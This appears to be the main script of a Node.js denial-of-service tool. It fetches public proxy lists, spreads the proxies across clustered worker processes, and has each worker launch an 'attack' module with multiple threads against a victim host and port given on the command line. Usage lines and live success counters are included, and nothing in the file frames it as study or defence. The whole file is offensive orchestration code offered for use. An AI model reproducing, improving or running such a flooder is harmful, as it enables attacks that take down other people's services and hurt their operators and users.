const net = require('net');
const fs = require('fs');
const https = require('https');
const http = require('http');
const cluster = require('cluster');
const os = require('os');

// ===== CONFIGURATION =====
const PROXY_SOURCES = {
    http: 'https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/http.txt',
    socks4: 'https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/socks4.txt',
    socks5: 'https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/socks5.txt'
};
const PROXY_FILE = 'http.txt';
const PROXY_TYPE = 'http';
const USER_AGENT_FILE = 'useragents.txt';
const UPDATE_INTERVAL_MS = 10 * 60 * 1000;
// =========================

function downloadUrl(url) {
    return new Promise((resolve, reject) => {
        const lib = url.startsWith('https') ? https : http;
        lib.get(url, { timeout: 30000 }, (res) => {
            if (res.statusCode !== 200) {
                reject(new Error(`HTTP ${res.statusCode} for ${url}`));
                return;
            }
            let data = '';
            res.on('data', (chunk) => data += chunk);
            res.on('end', () => resolve(data));
        }).on('error', reject);
    });
}

async function updateProxyList() {
    const url = PROXY_SOURCES[PROXY_TYPE];
    if (!url) {
        console.error(`Unknown proxy type: ${PROXY_TYPE}. Supported: ${Object.keys(PROXY_SOURCES).join(', ')}`);
        return 0;
    }
    try {
        const data = await downloadUrl(url);
        const lines = data.replace(/\r/g, '').split('\n')
            .map(l => l.trim())
            .filter(l => {
                const parts = l.split(':');
                return parts.length === 2 && parts[0].length > 0 && !isNaN(parseInt(parts[1], 10));
            });
        if (lines.length === 0) {
            console.warn('Warning: Downloaded proxy list is empty, keeping existing.');
            return 0;
        }
        fs.writeFileSync(PROXY_FILE, lines.join('\n'), 'utf-8');
        console.log(`Updated proxy list: ${lines.length} proxies saved to ${PROXY_FILE}`);
        return lines.length;
    } catch (err) {
        console.error(`Failed to download proxy list from ${url}: ${err.message}`);
        return 0;
    }
}

if (cluster.isPrimary) {
    const cpuCount = os.cpus().length;

    (async () => {
        await updateProxyList();

        setInterval(async () => {
            console.log('Master: Checking for proxy list update...');
            await updateProxyList();
        }, UPDATE_INTERVAL_MS);

        startCluster(cpuCount);
    })();

    function startCluster(cpuCount) {
        const proxies = fs.readFileSync(PROXY_FILE, 'utf-8')
            .replace(/\r/g, '')
            .split('\n')
            .filter(line => line.trim().length > 0);

        const proxyCount = proxies.length;
        if (proxyCount === 0) {
            console.error(`No proxies found in ${PROXY_FILE}`);
            process.exit(1);
        }

        const chunkSize = Math.max(1, Math.floor(proxyCount / cpuCount));
        let remaining = [...proxies];

        for (let i = 0; i < cpuCount; i++) {
            const worker = cluster.fork();
            const workerProxies = remaining.splice(0, chunkSize);
            if (workerProxies.length > 0) {
                worker.send({ id: Number(worker.id), proxy: workerProxies });
            }
        }

        if (remaining.length > 0) {
            const workers = Object.values(cluster.workers);
            for (let i = 0; i < remaining.length; i++) {
                workers[i % workers.length].send({ id: Number(workers[i % workers.length].id), proxy: [remaining[i]] });
            }
        }

        cluster.on('exit', (worker, code, signal) => {
            console.log(`Worker ${worker.id} died (code: ${code}, signal: ${signal})`);
            const newWorker = cluster.fork();
            newWorker.on('online', () => {
                newWorker.send({ id: Number(newWorker.id), requestProxy: true });
            });
        });

        console.log(`Master: ${cpuCount} workers launched with ${proxyCount} proxies`);
    }

} else {
    // Worker process
    let workerId = null;
    let proxyList = [];
    const userAgents = fs.readFileSync(USER_AGENT_FILE, 'utf-8')
        .replace(/\r/g, '')
        .split('\n')
        .filter(line => line.trim().length > 0);

    if (userAgents.length === 0) {
        console.error('No user agents found in useragents.txt');
        process.exit(1);
    }

    const attack = require('./attackv2');

    class Start {
        #stats;
        #checkInterval;
        #attack;

        constructor() {
            this.#stats = { errors: 0, success: 0, loop: 0 };
            this.#checkInterval = setInterval(() => {
                console.log(`Thread: ${workerId || process.pid} | errors(${this.#stats.errors}) | success(${this.#stats.success})`);
            }, 1000);
            this.#attack = new attack(userAgents, (stats) => {
                this.#stats.errors += stats.errors;
                this.#stats.success += stats.success;
            });
        }

        run(props) {
            if (!props || !props.method) return;

            if (props.method === 'attack') {
                for (let i = 0; i < (props.threads || 1); i++) {
                    this.#attack.start({
                        victim: props.victim,
                        proxy: props.proxy,
                        method: 'attack',
                        threads: 1,
                        requests: props.requests || 50
                    });
                }
            }
        }

        stop() {
            if (this.#attack && typeof this.#attack.stop === 'function') {
                this.#attack.stop();
            }
            if (this.#checkInterval) {
                clearInterval(this.#checkInterval);
                this.#checkInterval = null;
            }
        }

        getStats() {
            return { ...this.#stats };
        }
    }

    console.log(`Worker ${process.pid}: Loading proxy list.`);

    const start = new Start();
    let timeoutHandle = null;

    const victimHost = process.argv[2];
    const victimPort = parseInt(process.argv[3], 10);
    const duration = parseInt(process.argv[4], 10) || 60;

    if (!victimHost || !victimPort) {
        console.error('Usage: node script.js <target_host> <target_port> [duration_seconds]');
        console.error('Example: node script.js 192.168.1.100 80 120');
        process.exit(1);
    }

    process.on('message', (data) => {
        if (!data) return;

        if (data.requestProxy) {
            console.log(`Worker ${workerId || process.pid}: Requesting proxy assignment...`);
            return;
        }

        // Устанавливаем workerId только если он ещё не установлен
        if (workerId === null) {
            if (typeof data.id === 'number') {
                workerId = data.id;
            } else if (data.id) {
                workerId = String(data.id);
            } else {
                workerId = process.pid;
            }
        }

        if (data.proxy && Array.isArray(data.proxy)) {
            proxyList = data.proxy.filter(p => {
                const parts = p.split(':');
                return parts.length === 2 && parts[0].trim() && !isNaN(parseInt(parts[1], 10));
            });

            const victim = { host: victimHost, port: victimPort };

            for (const proxyEntry of proxyList) {
                const parts = proxyEntry.split(':');
                const proxyConfig = { host: parts[0], port: parseInt(parts[1], 10) };

                start.run({
                    victim,
                    proxy: proxyConfig,
                    method: 'attack',
                    threads: 8,
                    requests: 50
                });
            }

            console.log(`Worker ${workerId}: Launched attacks on ${proxyList.length} proxies`);
        }
    });

    const shutdown = () => {
        console.log(`Worker ${workerId || process.pid}: Shutting down...`);
        start.stop();
        if (timeoutHandle) clearTimeout(timeoutHandle);
        process.exit(0);
    };

    process.on('SIGINT', shutdown);
    process.on('SIGTERM', shutdown);

    timeoutHandle = setTimeout(() => {
        console.log(`Worker ${workerId || process.pid}: Duration reached, exiting.`);
        shutdown();
    }, duration * 1000);

    process.on('uncaughtException', (err) => {
        console.error(`Worker ${workerId || process.pid}: Uncaught exception:`, err.message);
    });

    process.on('unhandledRejection', (reason) => {
        console.error(`Worker ${workerId || process.pid}: Unhandled rejection:`, reason);
    });
}